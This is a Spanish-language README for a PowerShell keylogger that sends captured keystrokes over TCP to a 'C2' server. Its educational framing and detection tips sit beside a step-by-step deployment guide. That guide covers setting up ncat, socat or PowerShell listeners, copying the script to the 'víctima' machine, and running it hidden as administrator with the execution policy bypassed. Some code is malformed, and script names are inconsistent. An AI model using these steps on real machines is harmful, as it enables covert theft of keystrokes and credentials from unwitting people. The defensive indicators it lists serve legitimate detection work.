# 🕵️ Keylogger PowerShell C2 — Proyecto de investigación

Herramienta experimental desarrollada en PowerShell para estudiar los mecanismos de captura de eventos de teclado en Windows y los riesgos asociados a la comunicación TCP en escenarios de ciberseguridad.

El proyecto tiene como finalidad analizar técnicas utilizadas por amenazas de tipo *keylogger*, comprender los mecanismos de detección y estudiar las comunicaciones entre un equipo de laboratorio y un servidor de pruebas.

> ⚠️ **ADVERTENCIA LEGAL**
>
> Este proyecto se proporciona exclusivamente con fines educativos, investigación en ciberseguridad y análisis en laboratorios controlados.
>
> La captura de información sin el consentimiento explícito del propietario del equipo puede constituir una actividad ilegal. No debe utilizarse para recopilar credenciales, información personal ni datos de terceros.

## 📋 Características técnicas

- **Desarrollo en PowerShell:** implementación basada en herramientas nativas de Windows.
- **API de Windows:** estudio de mecanismos de consulta del estado de las teclas.
- **Detección de flancos:** análisis de transiciones entre estados de entrada.
- **Compatibilidad de teclado:** estudio de distribuciones de teclado, incluyendo el layout español.
- **Gestión de buffers:** análisis de acumulación temporal de eventos.
- **Comunicación TCP:** estudio del intercambio de información entre cliente y servidor.
- **Manejo de errores:** evaluación de fallos de conectividad y recuperación.
- **Sin dependencias externas:** utiliza componentes disponibles en Windows y .NET Framework.

## 🛠️ Tecnologías utilizadas

| Tecnología | Utilización |
|---|---|
| PowerShell | Lenguaje principal |
| Windows API | Consulta de eventos de teclado |
| .NET Framework | Componentes y funcionalidades del sistema |
| TCP/IP | Estudio de comunicaciones |
| Kali Linux | Entorno de laboratorio |
| Windows | Sistema de pruebas |

## 🧪 Entorno de investigación

Las pruebas deben realizarse exclusivamente en máquinas virtuales propias o entornos de laboratorio autorizados.

Componentes del laboratorio:

- Máquina Windows: entorno de análisis.
- Máquina Kali Linux: entorno de observación de red.
- Red aislada: comunicación controlada entre los equipos.
- Herramientas de análisis: Wireshark y registros del sistema.

## 🧠 Fundamentos técnicos

### 1. Detección de flancos

La detección de flancos permite identificar cambios en el estado de una entrada.

En el contexto de eventos de teclado, permite diferenciar una nueva pulsación de una tecla que permanece presionada.

### 2. Distribución del teclado español

Las distribuciones de teclado pueden modificar la interpretación de los códigos de tecla.

Entre los elementos que requieren especial atención se encuentran:

- Letras y caracteres alfabéticos.
- Mayúsculas y minúsculas.
- Shift y CapsLock.
- Teclado numérico.
- Caracteres especiales: ñ, ç, ¡, ¿ y otros símbolos.

### 3. Gestión de buffers

Un buffer permite almacenar temporalmente información antes de procesarla.

En este proyecto se estudia:

- Acumulación de eventos.
- Gestión de memoria temporal.
- Intervalos de procesamiento.
- Manejo de errores.
- Conservación de datos ante interrupciones.

### 4. Comunicación TCP

TCP permite establecer una comunicación entre dos extremos mediante una conexión orientada a flujo.

Desde una perspectiva defensiva, es importante analizar:

- Dirección IP de destino.
- Puerto de comunicación.
- Frecuencia de conexiones.
- Volumen de tráfico.
- Duración de las sesiones.
- Patrones de comunicación anómalos.

## 🔍 Análisis de seguridad y detección

Algunos indicadores que pueden ayudar a identificar comportamientos sospechosos son:

- Procesos de PowerShell ejecutándose en segundo plano.
- Consultas frecuentes a APIs relacionadas con eventos de teclado.
- Conexiones TCP persistentes o periódicas hacia destinos desconocidos.
- Ejecución de scripts con parámetros de modificación de políticas.
- Procesos que mantienen comunicaciones de red sin una justificación operativa.

### Herramientas recomendadas

- Wireshark: análisis del tráfico TCP.
- Windows Defender: detección de amenazas.
- Sysmon: monitorización de actividad del sistema.
- PowerShell Logging: auditoría de ejecución de scripts.
- Windows Event Viewer: revisión de eventos del sistema.

## 📝 Changelog / Historial de versiones

- **v1.0:** versión inicial del proyecto.
- **v1.1:** revisión del reconocimiento de eventos de teclado.
- **v1.2:** incorporación del concepto de detección de flancos.
- **v1.3:** mejoras en la gestión de buffers y tratamiento de errores.
- **v1.4:** revisión de compatibilidad con distribuciones de teclado y simplificación del código.

## 📚 Objetivos de aprendizaje

1. Comprender el funcionamiento de los eventos de teclado en Windows.
2. Estudiar las capacidades de PowerShell y las APIs del sistema.
3. Comprender los fundamentos de la comunicación TCP.
4. Identificar comportamientos asociados a herramientas de captura de entrada.
5. Investigar mecanismos de detección y prevención.

---

## 🚀 Instalación y Uso

Paso 1: Configurar el servidor C2

Edita las primeras líneas del script:

C2_IP     = "IP"   # IP de tu servidor (Kali/Pwnbox)
$C2_PUERTO = PUERTO # Puerto de escucha

Paso 2: Iniciar el Listener (Servidor C2)

Debes abrir un puerto a la escucha para recibir los datos. Tienes varias opciones dependiendo de tu sistema:
Opción A: En Linux (Kali, Pwnbox, etc.) usando ncat

ncat -lvnp TU_PUERTO_AQUI --keep

Nota: Usa --keep para que el listener no se cierre después de la primera conexión).
Opción B: En Linux usando socat (Recomendado por estabilidad)

socat TCP-LISTEN:TU_PUERTO_AQUI,reuseaddr,fork -

Opción C: En Windows (PowerShell)

Abre una consola de PowerShell como Administrador y ejecuta el siguiente bloque (recuerda cambiar el puerto):

$puerto = TU_PUERTO_AQUI
$listener = [System.Net.Sockets.TcpListener]::$puerto
$listener.Start()
Write-Host "Escuchando en el puerto $puerto... (Ctrl+C para salir)"

try {
    while ($true) {
        if (-not $listener.Pending()) {
            Start-Sleep -Milliseconds 200
            continue
        }
        $client = $listener.AcceptTcpClient()
        Write-Host "`n[+] Conexion desde $($client.Client.RemoteEndPoint)"
        $stream = $client.GetStream()
        $reader = New-Object System.IO.StreamReader($stream)
        try { while (($line = $reader.ReadLine()) -ne $null) { Write-Host $line } } catch {}
        Write-Host "[-] Cliente desconectado, esperando otra conexion..."
        $client.Close()
    }
}
finally {
    $listener.Stop()
    Write-Host "`nListener detenido, puerto liberado."
}

Paso 3: Ejecutar en la Víctima

    Copia el archivo del script en la máquina Windows víctima (Escritorio, carpeta TEMP, etc.).

    Abre PowerShell como Administrador (Haz clic derecho -> Ejecutar como Administrador).

    Ejecuta el script evadiendo las políticas de ejecución:

powershell -NoProfile -ExecutionPolicy Bypass -File "C:\Ruta\key_mo.ps1"

💡 Modo Debug: Si quieres ver si hay errores, puedes forzar al script a ejecutarse en primer plano (sin ocultarse) añadiendo -f $true al final:
powershell -NoProfile -ExecutionPolicy Bypass -File "C:\Ruta\he5.ps1" -f $true

📝 Changelog / Historial de Correcciones

    v1.0: Versión inicial (fallaba al capturar letras, repetía teclas).

    v1.1: Corrección del mapeo de letras y uso de -band 0x8000.

    v1.2: Añadido edge detection para eliminar repeticiones.

    v1.3: El buffer se limpia solo si el envío fue exitoso; intervalo aumentado para reducir ruido.

    v1.4 (Actual):

        Añadido soporte completo para el Numpad.

        Intervalo ajustado a 10-12 segundos.

        Mínimo de 5 caracteres para enviar (optimización de tráfico).

        Corrección de errores de codificación con caracteres especiales.

        Código refactorizado y simplificado.
